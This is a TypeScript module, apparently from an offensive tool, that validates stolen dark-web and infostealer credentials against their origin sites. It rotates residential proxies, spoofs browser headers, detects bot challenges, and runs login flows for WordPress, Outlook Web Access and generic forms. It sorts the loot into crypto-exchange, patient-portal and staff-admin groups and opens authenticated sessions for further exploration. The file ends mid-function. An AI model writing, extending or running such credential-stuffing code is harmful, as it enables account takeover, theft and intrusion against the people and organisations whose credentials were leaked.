/**
 * Dark-web credential login checker.
 *
 * Tests leaked DARKWEB login/password pairs against the site they were
 * harvested from, through the residential proxy pool. Each credential gets one
 * bounded attempt; per-host attempts are sequential with a delay so accounts
 * are not locked out. Read-only: login POST plus a post-login GET.
 *
 * Results are stored on LootCredential.validationStatus:
 *   ACTIVE   — login accepted (VALID)
 *   INACTIVE — login rejected (INVALID)
 *   UNKNOWN  — challenge / no form / locked / error
 */
import fs from "node:fs";
import { lookup as dnsLookup } from "node:dns/promises";
import { ProxyAgent, fetch as undiciFetch } from "undici";
import { prisma } from "../db";
import { openSecret } from "../campaigns/vault";

export type ProxyEntry = { host: string; port: number; user: string; pass: string; region: string };
export type LoginOutcomeName = "VALID" | "INVALID" | "LOCKED" | "CHALLENGE" | "NO_FORM" | "ERROR";
export type LoginCheckGroup = "staff" | "patient" | "shop" | "jvzoo" | "explodely" | "crypto" | "stealer" | "other" | "all";

const LOOT_SOURCES = ["DARKWEB", "STEALER"] as const;
const CRYPTO_HOST_RE =
  /binance|coinbase|kraken|kucoin|trust ?wallet|trustwallet|metamask|phantom|exodus|blockchain\.com|crypto\.com|bybit|okx|bitget|bitfinex|atomicwallet|ledger|trezor|electrum|mexc|gate\.io|huobi|robinhood|coinspot|cryptocom|tokenpocket|zerion/i;

export type LoginCheckResult = {
  id: string;
  login: string;
  provider: string;
  sourceUrl: string;
  flow: string;
  outcome: LoginOutcomeName;
  detail: string;
};

type FlowResult = { flow: string; outcome: LoginOutcomeName; detail: string };
type CookieLike = { headers: { getSetCookie?: () => string[] } };

// ── Proxy pool ──────────────────────────────────────────────────────────────

let poolCache: { path: string; mtimeMs: number; entries: ProxyEntry[] } | null = null;

export function proxiesPath(): string {
  return process.env.PROXIES_FILE?.trim() || "/opt/parasiite/proxies.txt";
}

export function loadProxyPool(): ProxyEntry[] {
  const file = proxiesPath();
  try {
    const stat = fs.statSync(file);
    if (poolCache && poolCache.path === file && poolCache.mtimeMs === stat.mtimeMs) return poolCache.entries;
    const entries: ProxyEntry[] = [];
    for (const line of fs.readFileSync(file, "utf8").split(/\r?\n/)) {
      const t = line.trim();
      if (!t || t.startsWith("#")) continue;
      const parts = t.split(":");
      if (parts.length < 4) continue;
      const host = parts[0]!.trim();
      const port = Number(parts[1]);
      const pass = parts[parts.length - 1]!;
      const user = parts.slice(2, -1).join(":");
      if (!host || !Number.isInteger(port) || port <= 0) continue;
      const region = /-country-([a-z]{2})(?:-|$)/i.exec(user)?.[1]?.toUpperCase() ?? "ANY";
      entries.push({ host, port, user, pass, region });
    }
    poolCache = { path: file, mtimeMs: stat.mtimeMs, entries };
    return entries;
  } catch {
    return poolCache && poolCache.path === file ? poolCache.entries : [];
  }
}

const rrCounters = new Map<string, number>();
const proxyHealth = new Map<string, number>();

function proxyKey(p: ProxyEntry): string {
  return `${p.host}:${p.port}:${p.user}`;
}

function markProxyFailure(p: ProxyEntry) {
  proxyHealth.set(proxyKey(p), Date.now() + 2 * 60_000);
}

export function regionForHost(hostname: string): string {
  if (/(^|\.)com\.au$|(^|\.)au$/i.test(hostname)) return "AU";
  if (/(^|\.)com\.sa$|(^|\.)sa$/i.test(hostname)) return "SA";
  return "ANY";
}

function pickProxy(hostname: string): ProxyEntry | null {
  const pool = loadProxyPool();
  if (!pool.length) return null;
  const now = Date.now();
  const healthy = (p: ProxyEntry) => (proxyHealth.get(proxyKey(p)) ?? 0) <= now;
  const wanted = regionForHost(hostname);
  let candidates = pool.filter((p) => p.region === wanted && healthy(p));
  if (!candidates.length) candidates = pool.filter((p) => p.region === "ANY" && healthy(p));
  if (!candidates.length) candidates = pool.filter((p) => p.region === wanted);
  if (!candidates.length) candidates = pool.filter((p) => p.region === "ANY");
  if (!candidates.length) candidates = pool;
  const next = rrCounters.get(wanted) ?? 0;
  rrCounters.set(wanted, next + 1);
  return candidates[next % candidates.length]!;
}

function agentFor(proxy: ProxyEntry): ProxyAgent {
  return new ProxyAgent({
    uri: `http://${proxy.host}:${proxy.port}`,
    token: "Basic " + Buffer.from(`${proxy.user}:${proxy.pass}`).toString("base64"),
    requestTls: { rejectUnauthorized: false },
  });
}

// ── Cookie jar + proxied HTTP ───────────────────────────────────────────────

class CookieJar {
  private map = new Map<string, string>();
  add(res: CookieLike) {
    const cookies = typeof res.headers.getSetCookie === "function" ? res.headers.getSetCookie() : [];
    for (const raw of cookies) {
      const pair = raw.split(";")[0] ?? "";
      const eq = pair.indexOf("=");
      if (eq > 0) this.map.set(pair.slice(0, eq).trim(), pair.slice(eq + 1).trim());
    }
  }
  header(): string {
    return [...this.map.entries()].map(([k, v]) => `${k}=${v}`).join("; ");
  }
  names(): string[] {
    return [...this.map.keys()];
  }
}

export type HttpResp = {
  status: number;
  location: string | null;
  body: string;
  finalUrl: string;
  header: (name: string) => string | null;
};

const BROWSER_HEADERS: Record<string, string> = {
  "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
  accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
  "accept-language": "en-US,en;q=0.9,ar;q=0.8",
  "upgrade-insecure-requests": "1",
};

async function request(opts: {
  url: string;
  method?: string;
  body?: string;
  headers?: Record<string, string>;
  jar: CookieJar;
  agent: ProxyAgent;
  timeoutMs?: number;
  follow?: number;
}): Promise<HttpResp> {
  let url = opts.url;
  let method = opts.method ?? "GET";
  let body = opts.body;
  const follow = opts.follow ?? 0;
  for (let hop = 0; hop <= follow; hop++) {
    const headers: Record<string, string> = { ...BROWSER_HEADERS, ...(opts.headers ?? {}) };
    const cookie = opts.jar.header();
    if (cookie) headers.cookie = cookie;
    const res = await undiciFetch(url, {
      method,
      body,
      headers,
      redirect: "manual",
      dispatcher: opts.agent,
      signal: AbortSignal.timeout(opts.timeoutMs ?? 9000),
    });
    opts.jar.add(res as unknown as CookieLike);
    const location = res.headers.get("location");
    const text = (await res.text()).slice(0, 400_000);
    const next = location ? new URL(location, url).toString() : null;
    if (hop < follow && res.status >= 300 && res.status < 400 && next) {
      url = next;
      if (res.status === 301 || res.status === 302 || res.status === 303) {
        method = "GET";
        body = undefined;
      }
      continue;
    }
    const headerMap = res.headers;
    return { status: res.status, location: next, body: text, finalUrl: url, header: (name) => headerMap.get(name) };
  }
  throw new Error("redirect limit exceeded");
}

// ── Detection helpers ───────────────────────────────────────────────────────

const CHALLENGE_RE =
  /just a moment|cf-chl|challenge-platform|checking your browser|attention required|ddos-guard|sucuri website firewall|cf-mitigated|enable javascript and cookies|access denied.*(cloudflare|sucuri)/i;

const LOCKED_RE = /too many (failed )?(login )?attempts|account (is |has been )?locked|temporarily locked|try again (in|after) \d+|limit of login attempts/i;

const ERROR_RE =
  /invalid|incorrect|wrong (password|username|login)|not match|does not match|login failed|authentication failed|failed to log|not registered|unrecognized|invalid credentials|كلمة المرور|اسم المستخدم|خطأ|غير صحيح/i;

const SUCCESS_RE = /logout|log out|sign out|dashboard|my account|myaccount|welcome|account settings|profile|orders|طلباتي|حسابي|تسجيل الخروج|لوحة التحكم/i;

function isChallenge(r: HttpResp): boolean {
  if ((r.header("cf-mitigated") ?? "").toLowerCase() === "challenge") return true;
  const head = r.body.slice(0, 8000);
  if ([403, 429, 503].includes(r.status) && (CHALLENGE_RE.test(head) || /cloudflare|sucuri|ddos-guard/i.test(r.header("server") ?? ""))) return true;
  if (r.status === 200 && /challenge-platform|cf_chl_opt|Just a moment\.\.\./i.test(head)) return true;
  return false;
}

type FormField = { name: string; type: string; value: string };
type ParsedForm = { action: string; method: string; fields: FormField[] };

function attr(tag: string, name: string): string | null {
  const re = new RegExp(`${name}\\s*=\\s*(?:"([^"]*)"|'([^']*)'|([^\\s>]+))`, "i");
  const m = re.exec(tag);
  return m ? (m[1] ?? m[2] ?? m[3] ?? "").replace(/&amp;/g, "&") : null;
}

function parseForms(html: string, baseUrl: string): ParsedForm[] {
  const forms: ParsedForm[] = [];
  const formRe = /<form\b[^>]*>([\s\S]*?)<\/form>/gi;
  let m: RegExpExecArray | null;
  while ((m = formRe.exec(html))) {
    const full = m[0];
    const openTag = full.slice(0, full.indexOf(">") + 1);
    const actionRaw = attr(openTag, "action") ?? "";
    let action = baseUrl;
    try {
      action = actionRaw ? new URL(actionRaw, baseUrl).toString() : baseUrl;
    } catch {
      action = baseUrl;
    }
    const method = (attr(openTag, "method") ?? "get").toLowerCase();
    const inner = m[1] ?? "";
    const fields: FormField[] = [];
    const inputRe = /<input\b[^>]*>/gi;
    let im: RegExpExecArray | null;
    while ((im = inputRe.exec(inner))) {
      const tag = im[0];
      const name = attr(tag, "name");
      if (!name) continue;
      fields.push({ name, type: (attr(tag, "type") ?? "text").toLowerCase(), value: attr(tag, "value") ?? "" });
    }
    forms.push({ action, method, fields });
  }
  return forms;
}

function pickLoginForm(forms: ParsedForm[]): ParsedForm | null {
  return forms.find((f) => f.fields.some((x) => x.type === "password")) ?? null;
}

const USER_FIELD_RE = /^(email|e-mail|username|user|login|loginname|log|user_email|useremail|mail|account|identifier|userid|user_id|login_id|uname|user_name|emailaddress)$/i;

function pickUserField(form: ParsedForm): FormField | null {
  const candidates = form.fields.filter((f) => ["text", "email", "tel", "number", ""].includes(f.type));
  for (const c of candidates) if (USER_FIELD_RE.test(c.name)) return c;
  for (const c of candidates) if (/user|email|login|mail|account/i.test(c.name)) return c;
  return candidates[0] ?? null;
}

// ── Flows ───────────────────────────────────────────────────────────────────

async function checkWordpress(host: string, login: string, password: string, agent: ProxyAgent): Promise<FlowResult> {
  const jar = new CookieJar();
  let origin = `https://${host}`;
  let page: HttpResp;
  try {
    page = await request({ url: `${origin}/wp-login.php`, jar, agent, timeoutMs: 9000 });
  } catch (e) {
    // https failed at network level — try plain http
    origin = `http://${host}`;
    page = await request({ url: `${origin}/wp-login.php`, jar, agent, timeoutMs: 9000 });
  }
  if (isChallenge(page)) return { flow: "wordpress", outcome: "CHALLENGE", detail: `challenge/block on wp-login (HTTP ${page.status})` };
  if (page.status >= 400) return { flow: "wordpress", outcome: "ERROR", detail: `wp-login GET HTTP ${page.status}` };
  if (!/user_login|wp-login|log\b/i.test(page.body.slice(0, 40000))) return { flow: "wordpress", outcome: "NO_FORM", detail: "wp-login page did not look like WordPress" };

  const body = new URLSearchParams({
    log: login,
    pwd: password,
    "wp-submit": "Log In",
    redirect_to: `${origin}/wp-admin/`,
    testcookie: "1",
  }).toString();
  const post = await request({
    url: `${origin}/wp-login.php`,
    method: "POST",
    body,
    headers: { "content-type": "application/x-www-form-urlencoded", origin, referer: `${origin}/wp-login.php` },
    jar,
    agent,
    timeoutMs: 9000,
  });
  if (isChallenge(post)) return { flow: "wordpress", outcome: "CHALLENGE", detail: `challenge on wp-login POST (HTTP ${post.status})` };
  if (LOCKED_RE.test(post.body.slice(0, 20000))) return { flow: "wordpress", outcome: "LOCKED", detail: "WordPress login-attempt limit message" };

  const loggedIn = jar.names().some((n) => n.startsWith("wordpress_logged_in_"));
  const loc = post.location ?? "";
  if (loggedIn || (post.status >= 300 && post.status < 400 && /wp-admin/i.test(loc))) {
    // Confirm admin area access and whether the account can list users.
    let usersStatus = 0;
    let canListUsers = false;
    try {
      const admin = await request({ url: `${origin}/wp-admin/users.php`, jar, agent, timeoutMs: 9000, follow: 2 });
      usersStatus = admin.status;
      canListUsers = admin.status === 200 && !/wp-login\.php/i.test(admin.finalUrl) && /users\.php|user-search|list-table|role-/i.test(admin.body.slice(0, 120000));
      if (/two[-_ ]?factor|2fa|two_factor/i.test(admin.finalUrl + admin.body.slice(0, 3000))) {
        return { flow: "wordpress", outcome: "VALID", detail: "WordPress login OK; 2FA prompt" };
      }
    } catch {
      /* evidence GET failed; login itself is still valid */
    }
    return {
      flow: "wordpress",
      outcome: "VALID",
      detail: `WordPress login OK; users.php HTTP ${usersStatus}${canListUsers ? " (user list accessible)" : ""}`,
    };
  }
  if (/login_error/i.test(loc) || ERROR_RE.test(post.body.slice(0, 20000))) {
    return { flow: "wordpress", outcome: "INVALID", detail: "WordPress rejected credentials" };
  }
  if (post.status >= 400) return { flow: "wordpress", outcome: "ERROR", detail: `wp-login POST HTTP ${post.status}` };
  return { flow: "wordpress", outcome: "INVALID", detail: `no session cookie after POST (HTTP ${post.status})` };
}

function parseHiddenInputs(html: string): Array<{ name: string; value: string }> {
  const out: Array<{ name: string; value: string }> = [];
  const re = /<input\b[^>]*>/gi;
  let m: RegExpExecArray | null;
  while ((m = re.exec(html))) {
    const tag = m[0];
    if ((attr(tag, "type") ?? "").toLowerCase() !== "hidden") continue;
    const name = attr(tag, "name");
    if (name) out.push({ name, value: attr(tag, "value") ?? "" });
  }
  return out;
}

async function checkOwa(host: string, login: string, password: string, agent: ProxyAgent): Promise<FlowResult> {
  const jar = new CookieJar();
  let origin = `https://${host}`;
  let logonUrl = `${origin}/owa/auth/logon.aspx?replaceCurrent=1&url=${encodeURIComponent(`${origin}/owa/`)}`;
  let page: HttpResp;
  try {
    page = await request({ url: logonUrl, jar, agent, timeoutMs: 9000, follow: 2 });
  } catch {
    origin = `http://${host}`;
    logonUrl = `${origin}/owa/auth/logon.aspx?replaceCurrent=1&url=${encodeURIComponent(`${origin}/owa/`)}`;
    page = await request({ url: logonUrl, jar, agent, timeoutMs: 9000, follow: 2 });
  }
  if (isChallenge(page)) return { flow: "owa", outcome: "CHALLENGE", detail: `challenge/block on OWA logon (HTTP ${page.status})` };
  if (page.status >= 500) return { flow: "owa", outcome: "ERROR", detail: `OWA logon GET HTTP ${page.status}` };
  if (page.status >= 400) return { flow: "owa", outcome: "ERROR", detail: `OWA logon GET HTTP ${page.status}` };
  const hidden = parseHiddenInputs(page.body);
  if (!/password/i.test(page.body.slice(0, 120000))) return { flow: "owa", outcome: "NO_FORM", detail: "OWA logon page had no password field" };
  const params = new URLSearchParams();
  for (const h of hidden) params.set(h.name, h.value);
  params.set("username", login);
  params.set("password", password);
  params.set("destination", `${origin}/owa/`);
  params.set("flags", "4");
  params.set("isUtf8", "1");
  const post = await request({
    url: logonUrl,
    method: "POST",
    body: params.toString(),
    headers: { "content-type": "application/x-www-form-urlencoded", origin, referer: logonUrl },
    jar,
    agent,
    timeoutMs: 9000,
  });
  if (isChallenge(post)) return { flow: "owa", outcome: "CHALLENGE", detail: "challenge on OWA logon POST" };
  const loc = post.location ?? "";
  const authCookie = jar.names().some((n) => /cadata|ASPXAUTH|ClientId|PrivateCookies/i.test(n));
  if ((post.status >= 300 && post.status < 400 && !/logon\.aspx/i.test(loc)) || authCookie) {
    return { flow: "owa", outcome: "VALID", detail: `OWA login OK (redirect ${loc ? loc.split("?")[0] : "none"})` };
  }
  if (LOCKED_RE.test(post.body.slice(0, 20000))) return { flow: "owa", outcome: "LOCKED", detail: "OWA account-locked message" };
  if (ERROR_RE.test(post.body.slice(0, 20000)) || post.status === 200) {
    return { flow: "owa", outcome: "INVALID", detail: "OWA rejected credentials" };
  }
  return { flow: "owa", outcome: "ERROR", detail: `OWA POST HTTP ${post.status}` };
}

async function checkGeneric(startUrl: string, login: string, password: string, agent: ProxyAgent): Promise<FlowResult> {
  const jar = new CookieJar();
  const page = await request({ url: startUrl, jar, agent, timeoutMs: 9000, follow: 4 });
  if (isChallenge(page)) return { flow: "generic", outcome: "CHALLENGE", detail: `challenge/block (HTTP ${page.status})` };
  if (page.status >= 400) return { flow: "generic", outcome: "ERROR", detail: `landing HTTP ${page.status}` };
  const forms = parseForms(page.body, page.finalUrl);
  const form = pickLoginForm(forms);
  if (!form) return { flow: "generic", outcome: "NO_FORM", detail: "no classic HTML login form found" };
  const userField = pickUserField(form);
  const passField = form.fields.find((f) => f.type === "password");
  if (!userField || !passField) return { flow: "generic", outcome: "NO_FORM", detail: "login form fields not identified" };
  const params = new URLSearchParams();
  for (const f of form.fields) {
    if (f.type === "hidden") params.set(f.name, f.value);
  }
  params.set(userField.name, login);
  params.set(passField.name, password);
  const submit = form.fields.find((f) => f.type === "submit" || (f.type === "button" && /log|sign|submit|دخول/i.test(f.value + f.name)));
  if (submit) params.set(submit.name, submit.value);

  const beforeCookies = new Set(jar.names());
  const isGet = form.method === "get";
  const postUrl = isGet ? `${form.action}${form.action.includes("?") ? "&" : "?"}${params.toString()}` : form.action;
  const post = await request({
    url: postUrl,
    method: isGet ? "GET" : "POST",
    body: isGet ? undefined : params.toString(),
    headers: isGet ? { referer: page.finalUrl } : { "content-type": "application/x-www-form-urlencoded", origin: new URL(form.action).origin, referer: page.finalUrl },
    jar,
    agent,
    timeoutMs: 9000,
  });
  if (isChallenge(post)) return { flow: "generic", outcome: "CHALLENGE", detail: `challenge on login POST (HTTP ${post.status})` };
  if (LOCKED_RE.test(post.body.slice(0, 20000))) return { flow: "generic", outcome: "LOCKED", detail: "locked / too many attempts message" };

  let landing = post;
  if (post.status >= 300 && post.status < 400 && post.location) {
    landing = await request({ url: post.location, jar, agent, timeoutMs: 9000, follow: 3 });
  }
  if (isChallenge(landing)) return { flow: "generic", outcome: "CHALLENGE", detail: "challenge after login POST" };
  const body = landing.body.slice(0, 120000);
  const finalPath = landing.finalUrl;
  const stillHasPassword = Boolean(pickLoginForm(parseForms(body, finalPath)));
  const newCookies = jar.names().filter((n) => !beforeCookies.has(n));
  if (!stillHasPassword && (newCookies.length > 0 || SUCCESS_RE.test(body))) {
    const hint = SUCCESS_RE.test(body) ? " / account marker found" : "";
    return { flow: "generic", outcome: "VALID", detail: `login accepted; landed ${finalPath.split("?")[0].slice(0, 120)}${hint}` };
  }
  if (stillHasPassword) {
    if (ERROR_RE.test(body.slice(0, 40000))) return { flow: "generic", outcome: "INVALID", detail: "login form re-shown with error" };
    return { flow: "generic", outcome: "INVALID", detail: "login form still shown after POST" };
  }
  return { flow: "generic", outcome: "INVALID", detail: `no session change (HTTP ${landing.status})` };
}

// ── Single credential ───────────────────────────────────────────────────────

export async function checkCredential(row: {
  id: string;
  login: string | null;
  provider: string;
  sourceUrl: string;
  secretCipher: string;
}): Promise<LoginCheckResult> {
  const base = { id: row.id, login: row.login ?? "", provider: row.provider, sourceUrl: row.sourceUrl };
  const login = row.login?.trim() ?? "";
  if (!login) return { ...base, flow: "none", outcome: "NO_FORM", detail: "no login value" };
  let password = "";
  try {
    password = openSecret(row.secretCipher);
  } catch {
    return { ...base, flow: "none", outcome: "ERROR", detail: "vault decrypt failed" };
  }
  let host = "";
  let urlPath = "/";
  let protocol = "https:";
  try {
    const u = new URL(row.sourceUrl.includes("://") ? row.sourceUrl : `https://${row.sourceUrl}`);
    host = u.hostname.toLowerCase().replace(/^www\./, "");
    protocol = u.protocol === "http:" ? "http:" : "https:";
    urlPath = `${u.pathname}${u.search}`;
  } catch {
    return { ...base, flow: "none", outcome: "ERROR", detail: "invalid source URL" };
  }
  if (!host) return { ...base, flow: "none", outcome: "ERROR", detail: "missing host" };
  // Fast DNS pre-check: skip dead domains without burning proxy time.
  try {
    await Promise.race([
      dnsLookup(host),
      new Promise((_, reject) => setTimeout(() => reject(new Error("dns-timeout")), 3000)),
    ]);
  } catch (error) {
    const code = (error as NodeJS.ErrnoException | undefined)?.code;
    if (code === "ENOTFOUND" || code === "ENODATA") {
      return { ...base, flow: "dns", outcome: "ERROR", detail: "domain does not resolve (dead domain)" };
    }
    // DNS timeout/unclear: still try through the proxy (it resolves remotely).
  }
  if (!loadProxyPool().length) return { ...base, flow: "none", outcome: "ERROR", detail: "no proxies configured" };
  const isWp = /wp-login|wp-admin/i.test(urlPath);
  const isOwa = /\/owa(\/|$)|logon\.aspx/i.test(urlPath) || /^webmail\./i.test(host);
  const flowName = isWp ? "wordpress" : isOwa ? "owa" : "generic";
  const startUrl = `${protocol}//${host}${urlPath}`;
  let lastError = "";
  for (let attempt = 0; attempt < 3; attempt++) {
    const proxy = pickProxy(host);
    if (!proxy) break;
    const agent = agentFor(proxy);
    try {
      if (isWp) return { ...base, ...(await checkWordpress(host, login, password, agent)) };
      if (isOwa) return { ...base, ...(await checkOwa(host, login, password, agent)) };
      return { ...base, ...(await checkGeneric(startUrl, login, password, agent)) };
    } catch (error) {
      markProxyFailure(proxy);
      lastError = error instanceof Error ? (error.name === "TimeoutError" || /timed? ?out/i.test(error.message) ? "timeout" : error.message) : "network error";
    } finally {
      await agent.close().catch(() => {});
    }
  }
  return { ...base, flow: flowName, outcome: "ERROR", detail: (lastError || "network error").slice(0, 160) };
}

// ── Grouping / batch runner ─────────────────────────────────────────────────

export function classifyUrl(sourceUrl: string): "staff" | "patient" | "shop" | "other" {
  const u = sourceUrl.toLowerCase();
  if (/wp-login|wp-admin|\/owa|webmail\.|admin|cms\.|dashboard|\bstaff\b|employee/.test(u)) return "staff";
  if (/patient|portal|myclinic|pubsignup/.test(u)) return "patient";
  if (/login|signin|account|customer|auth/.test(u)) return "shop";
  return "other";
}

function isJvzoo(row: { provider: string; sourceUrl: string }): boolean {
  return /jvzoo/i.test(row.provider) || /jvzoo\.com/i.test(row.sourceUrl);
}

function isExplodely(row: { provider: string; sourceUrl: string }): boolean {
  return /explodely/i.test(row.provider) || /explodely\.com/i.test(row.sourceUrl);
}

function isCrypto(row: { provider: string; sourceUrl: string; label?: string }): boolean {
  return CRYPTO_HOST_RE.test(`${row.provider} ${row.sourceUrl} ${row.label ?? ""}`);
}

function matchesGroup(
  row: { provider: string; sourceUrl: string; label?: string; sourceKind?: string },
  group: LoginCheckGroup,
): boolean {
  const jv = isJvzoo(row);
  if (group === "all") return true;
  if (group === "jvzoo") return jv;
  if (group === "explodely") return isExplodely(row);
  if (group === "crypto") return isCrypto(row);
  if (group === "stealer") return row.sourceKind === "STEALER";
  if (jv || isExplodely(row) || isCrypto(row)) return false;
  return classifyUrl(row.sourceUrl) === group;
}

function hostOf(sourceUrl: string): string {
  try {
    return new URL(sourceUrl.includes("://") ? sourceUrl : `https://${sourceUrl}`).hostname.toLowerCase().replace(/^www\./, "");
  } catch {
    return sourceUrl.slice(0, 40);
  }
}

function statusForOutcome(outcome: LoginOutcomeName): string {
  if (outcome === "VALID") return "ACTIVE";
  if (outcome === "INVALID") return "INACTIVE";
  return "UNKNOWN";
}

const sleep = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));

export type LoginCheckBatchResult = {
  checked: number;
  outcomes: Record<LoginOutcomeName, number>;
  results: Array<Pick<LoginCheckResult, "id" | "login" | "provider" | "outcome" | "flow" | "detail">>;
  pendingAfter: number;
};

export async function runLoginChecks(
  userId: string,
  opts: { group?: LoginCheckGroup; host?: string; limit?: number; concurrency?: number; delayMs?: number } = {},
): Promise<LoginCheckBatchResult> {
  const group = opts.group ?? "staff";
  const limit = Math.min(Math.max(Math.floor(opts.limit ?? 15), 1), 60);
  const concurrency = Math.min(Math.max(Math.floor(opts.concurrency ?? 3), 1), 6);
  const delayMs = Math.min(Math.max(Math.floor(opts.delayMs ?? 1800), 300), 10_000);
  if (!loadProxyPool().length) throw new Error(`No proxies configured. Add lines to ${proxiesPath()}.`);

  const pending = await prisma.lootCredential.findMany({
    where: {
      userId,
      sourceKind: { in: [...LOOT_SOURCES] },
      validationStatus: "UNVALIDATED",
      ...(opts.host ? { OR: [{ provider: { contains: opts.host } }, { sourceUrl: { contains: opts.host } }] } : {}),
    },
    select: { id: true, login: true, provider: true, label: true, sourceUrl: true, sourceKind: true },
    orderBy: { id: "asc" },
    take: 4000,
  });

  const filtered = pending.filter((row) => {
    if (!row.login?.trim()) return false;
    return matchesGroup(row, group);
  });

  const byHost = new Map<string, typeof filtered>();
  for (const row of filtered) {
    const h = hostOf(row.sourceUrl);
    const list = byHost.get(h) ?? [];
    list.push(row);
    byHost.set(h, list);
  }
  const hostKeys = [...byHost.keys()].sort();
  const selected: typeof filtered = [];
  for (let round = 0; selected.length < limit && hostKeys.length > 0; round++) {
    let added = 0;
    for (const h of hostKeys) {
      const item = byHost.get(h)![round];
      if (item) {
        selected.push(item);
        added++;
        if (selected.length >= limit) break;
      }
    }
    if (added === 0) break;
  }

  const rows = await prisma.lootCredential.findMany({
    where: { id: { in: selected.map((r) => r.id) } },
    select: { id: true, login: true, provider: true, sourceUrl: true, secretCipher: true },
  });
  const rowById = new Map(rows.map((r) => [r.id, r]));
  const queues = new Map<string, typeof rows>();
  for (const sel of selected) {
    const row = rowById.get(sel.id);
    if (!row) continue;
    const h = hostOf(row.sourceUrl);
    const list = queues.get(h) ?? [];
    list.push(row);
    queues.set(h, list);
  }
  const queueList = [...queues.values()];
  const outcomes: Record<LoginOutcomeName, number> = { VALID: 0, INVALID: 0, LOCKED: 0, CHALLENGE: 0, NO_FORM: 0, ERROR: 0 };
  const results: LoginCheckResult[] = [];
  let qIndex = 0;

  async function worker() {
    while (true) {
      const myIndex = qIndex++;
      if (myIndex >= queueList.length) return;
      const queue = queueList[myIndex]!;
      for (let i = 0; i < queue.length; i++) {
        const row = queue[i]!;
        const result = await checkCredential(row);
        results.push(result);
        outcomes[result.outcome]++;
        const detail = `login-check ${new Date().toISOString().slice(0, 19)}Z [${result.flow}] ${result.outcome}: ${result.detail}`.slice(0, 480);
        await prisma.lootCredential
          .update({ where: { id: row.id }, data: { validationStatus: statusForOutcome(result.outcome), validationDetail: detail, lastCheckedAt: new Date() } })
          .catch(() => null);
        if (i < queue.length - 1) await sleep(delayMs);
      }
    }
  }
  await Promise.all(Array.from({ length: Math.min(concurrency, queueList.length) }, () => worker()));

  let pendingAfter = 0;
  try {
    pendingAfter = (await pendingForGroup(userId, group)).pending;
  } catch {
    pendingAfter = -1;
  }

  return {
    checked: results.length,
    outcomes,
    results: results.map((r) => ({ id: r.id, login: r.login, provider: r.provider, outcome: r.outcome, flow: r.flow, detail: r.detail })),
    pendingAfter,
  };
}

async function pendingForGroup(userId: string, group: LoginCheckGroup): Promise<{ pending: number; rows: Array<{ provider: string; sourceUrl: string; validationStatus: string }> }> {
  const rows = await prisma.lootCredential.findMany({
    where: { userId, sourceKind: { in: [...LOOT_SOURCES] } },
    select: { provider: true, label: true, sourceUrl: true, sourceKind: true, validationStatus: true },
  });
  const rowsFiltered = rows.filter((row) => matchesGroup(row, group));
  return { pending: rowsFiltered.filter((r) => r.validationStatus === "UNVALIDATED").length, rows: rowsFiltered };
}

export async function loginCheckStatus(userId: string) {
  const pool = loadProxyPool();
  const byRegion: Record<string, number> = {};
  for (const p of pool) byRegion[p.region] = (byRegion[p.region] ?? 0) + 1;
  const rows = await prisma.lootCredential.findMany({
    where: { userId, sourceKind: { in: [...LOOT_SOURCES] } },
    select: { provider: true, label: true, sourceUrl: true, sourceKind: true, validationStatus: true },
  });
  type GroupStat = { total: number; pending: number; active: number; inactive: number; unknown: number };
  const groups: Record<string, GroupStat> = {};
  const blank = (): GroupStat => ({ total: 0, pending: 0, active: 0, inactive: 0, unknown: 0 });
  const bump = (stat: GroupStat, status: string) => {
    stat.total++;
    if (status === "UNVALIDATED") stat.pending++;
    else if (status === "ACTIVE") stat.active++;
    else if (status === "INACTIVE") stat.inactive++;
    else stat.unknown++;
  };
  for (const row of rows) {
    const key = isJvzoo(row) ? "jvzoo" : isExplodely(row) ? "explodely" : isCrypto(row) ? "crypto" : row.sourceKind === "STEALER" ? "stealer" : classifyUrl(row.sourceUrl);
    const stat = (groups[key] ??= blank());
    bump(stat, row.validationStatus);
    bump((groups.all ??= blank()), row.validationStatus);
  }
  const activeLogins = await prisma.lootCredential.findMany({
    where: { userId, sourceKind: { in: [...LOOT_SOURCES] }, validationStatus: "ACTIVE" },
    select: { id: true, login: true, provider: true, sourceUrl: true, validationDetail: true, lastCheckedAt: true },
    orderBy: { lastCheckedAt: "desc" },
    take: 100,
  });
  return { proxies: { total: pool.length, byRegion, file: proxiesPath() }, groups, activeLogins };
}

export async function resetLoginChecks(userId: string, opts: { group?: LoginCheckGroup; host?: string } = {}) {  const group = opts.group ?? "all";
  const rows = await prisma.lootCredential.findMany({
    where: {
      userId,
      sourceKind: { in: [...LOOT_SOURCES] },
      ...(opts.host ? { OR: [{ provider: { contains: opts.host } }, { sourceUrl: { contains: opts.host } }] } : {}),
    },
    select: { id: true, provider: true, label: true, sourceUrl: true, sourceKind: true, validationStatus: true },
  });
  const ids = rows
    .filter((row) => matchesGroup(row, group))
    .filter((row) => row.validationStatus !== "UNVALIDATED")
    .map((row) => row.id);
  if (!ids.length) return { reset: 0 };
  const res = await prisma.lootCredential.updateMany({
    where: { id: { in: ids } },
    data: { validationStatus: "UNVALIDATED", validationDetail: null, lastCheckedAt: null },
  });
  return { reset: res.count };
}

// ── Authenticated session (used by the Explorer agent) ──────────────────────

export type AuthedSession = {
  flow: string;
  host: string;
  landingUrl: string;
  landingBody: string;
  request: (url: string, opts?: { follow?: number; timeoutMs?: number }) => Promise<HttpResp>;
  close: () => Promise<void>;
};

/**
 * Log in with a stored credential and return the live authenticated session
 * (cookie jar + proxy agent) plus a read-only GET helper.
 */
export async function openAuthenticatedSession(input: {
  login: string;
  secretCipher: string;
  sourceUrl: string;
}): Promise<AuthedSession | null> {
  const login = input.login.trim();
  if (!login) return null;
  let password = "";
  try {
    password = openSecret(input.secretCipher);
  } catch {
    return null;
  }
  let host = "";
  let urlPath = "/";
  let protocol = "https:";
  try {
    const u = new URL(input.sourceUrl.includes("://") ? input.sourceUrl : `https://${input.sourceUrl}`);
    host = u.hostname.toLowerCase().replace(/^www\./, "");
    protocol = u.protocol === "http:" ? "http:" : "https:";
    urlPath = `${u.pathname}${u.search}`;
  } catch {
    return null;
  }
  if (!host) return null;
  for (let attempt = 0; attempt < 3; attempt++) {
    const proxy = pickProxy(host);
    if (!proxy) return null;
    const session = await openSessionWithProxy(proxy, host, protocol, urlPath, login, password);
    if (session === "RETRY") continue;
    return session;
  }
  return null;
}

async function openSessionWithProxy(
